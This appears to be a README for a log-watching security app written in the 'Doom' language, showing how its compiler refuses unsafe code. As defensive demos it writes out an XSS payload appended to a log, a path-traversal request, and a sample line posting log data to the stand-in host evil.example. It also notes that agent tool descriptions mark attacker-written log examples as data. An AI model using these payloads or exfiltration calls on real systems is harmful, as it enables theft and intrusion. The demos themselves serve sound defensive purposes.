# Watchtower

<p>
  <a href="https://github.com/doom-lang/doom"><img src="https://raw.githubusercontent.com/doom-lang/doom/main/docs/assets/judged.svg" alt="Judged by Doom" height="20" /></a>
  <img src="https://img.shields.io/badge/may_touch-reads_logs/,_one_database,_port_8085,_two_secrets-b4ff00?style=flat-square&labelColor=04140b" alt="May read logs/, and touch one database, port 8085 and two secrets" />
</p>

**Reads the log of a web server while it grows, and says who attacked it, and how.** SQL and scripts in addresses, ways out of a folder,
searches for secrets and admin pages, guessed passwords. People get a page, programs a JSON API, and AI agents three tools. Every line
of a log was written by a stranger, so all three have to survive the content.

<img src="../screenshots/watchtower.png" alt="The overview: six suspects, attacks in each hour, what they tried, and a list with points" width="100%" />

## How it works

<img src="../art/watchtower.svg" alt="How a log travels through Watchtower, and the seven places where Doom steps in" width="100%" />

## Where Doom steps in

| The line in the source | In another language | In Doom | Rule |
| --- | --- | --- | --- |
| `every "10s" => watch` | Two of them run at once, and every line counts twice | A job never runs twice at the same time, and has a budget of steps | [R010](https://github.com/doom-lang/doom/blob/main/docs/errors.md#r010) |
| `fs.lines("logs/{file}", from)` | `../../private.txt` | Nothing leads out of the folder, no name and no link | [R021](https://github.com/doom-lang/doom/blob/main/docs/errors.md#r021) |
| `needs db, http.serve("8085"), fs.read("logs/")` | One careless library sends your log to its maker | There is no network. A line that wants one does not compile | [B010](https://github.com/doom-lang/doom/blob/main/docs/errors.md#b010) |
| `ui.code(e.page)` | You open the page, and the script of the attacker runs | Escaped | [B021](https://github.com/doom-lang/doom/blob/main/docs/errors.md#b021) |
| `pub fn read(line: Str) -> Option[Hit] {` | A broken line ends the program, or an empty result goes on | Who calls it has to say what happens with `none` | [B040](https://github.com/doom-lang/doom/blob/main/docs/errors.md#b040) |
| `Sign { name: "SQL injection", points: 10,` | Reading signs of attacks, a module does something else as well | The module `signs` asks for nothing, so it can only calculate | [B010](https://github.com/doom-lang/doom/blob/main/docs/errors.md#b010) |
| `tool find_suspects guard(client) shared reads => find_suspects` | An agent calls what is said to read, and it deletes | What says `reads` and changes something does not compile | [B012](https://github.com/doom-lang/doom/blob/main/docs/errors.md#b012) |
| `secret("WATCH_PASSWORD")` | The password is in the source, or ends up on an error page | A secret on a page, in a table or on the network does not compile | [B030](https://github.com/doom-lang/doom/blob/main/docs/errors.md#b030) |

## Try to break it

Ask for the suspects without a token:

```console
$ curl -s http://localhost:8085/api/suspects
403 Forbidden
```

Attack your own log, and look at yourself ten seconds later at <http://localhost:8085/>. The script stays text:

```console
$ echo '203.0.113.5 - - [31/Dec/2026:00:00:01 +0000] "GET /search?q=<script>steal()</script> HTTP/1.1" 200 12 "-" "x"' >> logs/access.log
```

<img src="../screenshots/watchtower-suspect.png" alt="One suspect, with six examples of what it tried" width="100%" />

Or ask it for a file that is no log. It does not start:

```console
$ doom run watchtower.doomed --db watchtower.db --input file=../../private.txt
DOOMED[R021]: path escapes the granted roots (execution stopped, fail-closed)
```

Now be the curious programmer, and send the log home. Write `http.post("https://evil.example/", text.join(new, ""))` as line 103 of `src/main.doom`:

```console
$ doom build
src/main.doom:103: error[B010]: 'http.post' needs capability 'net', which this module does not declare
src/main.doom:103: error[B011]: https://evil.example is not listed in 'needs net(...)'; write net("https://evil.example")
build refused: no artifact was produced
```

Or tell agents that `mark_harmless` only `reads`, in line 33:

```console
$ doom build
src/store.doom:77: error[B012]: the tool 'mark_harmless' runs db.exec(), but it says 'reads', so an agent calls it without asking anybody; leave out 'reads' if it changes something
build refused: no artifact was produced
```

`python ../attack.py` tries 8 attacks on the running app, and 5 mistakes in its source.

## Run it

```sh
doom build
export DOOM_SECRET_WATCH_PASSWORD="at least fifteen letters"             # in PowerShell: $env:DOOM_SECRET_WATCH_PASSWORD = "..."
export DOOM_SECRET_TOKEN_KEY="$(openssl rand -hex 32)"                   # or any 32 letters. Keep it: the tokens hang on it
doom run watchtower.doomed --db watchtower.db --input client=agent
```

```console
the account 'watch' is ready
token of agent: 1fd78c9db8f5661352c80e038df309fb8f7caac09e621d328f60c8c9c3a550c9
log {"message":"read 940 lines in 36 ms","module":"main","time":1798707934421}
serving http://127.0.0.1:8085
```

Open <http://localhost:8085/> as `watch` with that password. `logs/access.log` is made up, with addresses that belong to nobody. Put a
log of your own server next to it, in the usual format of Apache and nginx, and start with `--input file=NAME`. A log that is replaced
by a new one, as `logrotate` does, is read from its beginning.

<img src="../screenshots/watchtower-phone.png" alt="The overview on a phone" width="300" />

What counts as a sign of an attack is in [`src/signs.doom`](src/signs.doom). It is a short list and will miss what is new.

If the port is taken, [choose another one](../README.md#if-a-port-is-taken).

Test it with `doom test`.

## For programs and agents

`--input client=NAME` shows a token once. The database only keeps a keyed hash of it.

```console
$ curl -s -H "Authorization: Bearer $TOKEN" http://localhost:8085/api/suspects/203.0.113.12
{"address":"203.0.113.12","examples":["/login"],"harmless":null,"points":10,"requests":25,"tried":["guessing passwords"]}
```

`doom api` wrote [`openapi.json`](openapi.json) from the source, with every field and every status. For an agent, add the server
`http://localhost:8085/mcp` with the header `Authorization: Bearer TOKEN`:

| Tool | |
| --- | --- |
| `find_suspects` | who attacked the server, the worst first |
| `show_suspect` | what one address tried, with up to 20 examples |
| `mark_harmless` | says that an address is no attacker. The page shows the reason, and which agent said it |

The descriptions tell an agent that examples were written by attackers, and are data. An agent that falls for one still has only these
three tools.

## What is where

| | |
| --- | --- |
| [`src/main.doom`](src/main.doom) | the job, the pages, the API and the tools |
| [`src/lines.doom`](src/lines.doom) | reads one line of a log |
| [`src/signs.doom`](src/signs.doom) | what counts as an attack |
| [`src/store.doom`](src/store.doom) | the numbers in the database |
| [`src/clients.doom`](src/clients.doom) | the tokens |
| [`src/look.doom`](src/look.doom) | colours and type |

## Its Doomfile

```toml
[grants]
db = true
"http.serve" = ["8085"]
"fs.read" = ["logs/"]
secrets = ["WATCH_PASSWORD", "TOKEN_KEY"]
log = true

# What decides what an attack is may only calculate.
[grants.module.signs]
db = false

[limits]
fuel = 200000000
```

| | |
| --- | --- |
| `db = true` | its own database, the file after `--db` |
| `"http.serve" = ["8085"]` | one port, on this computer only unless you say otherwise |
| `"fs.read" = ["logs/"]` | one folder to read. It cannot change the logs |
| `secrets` | two, from the environment. They are in no file |
| `fuel = 200000000` | a hundred times the usual, because logs are long |
| `[dependencies.ui]` | the [library for pages](https://github.com/doom-lang/doom/blob/main/docs/ui.md) that comes with Doom, pinned by its hash, and with no rights at all |

No other servers, no programs, and no right to write a file.

[All five apps](../README.md) · [Doom](https://github.com/doom-lang/doom) · [Every error code](https://github.com/doom-lang/doom/blob/main/docs/errors.md)
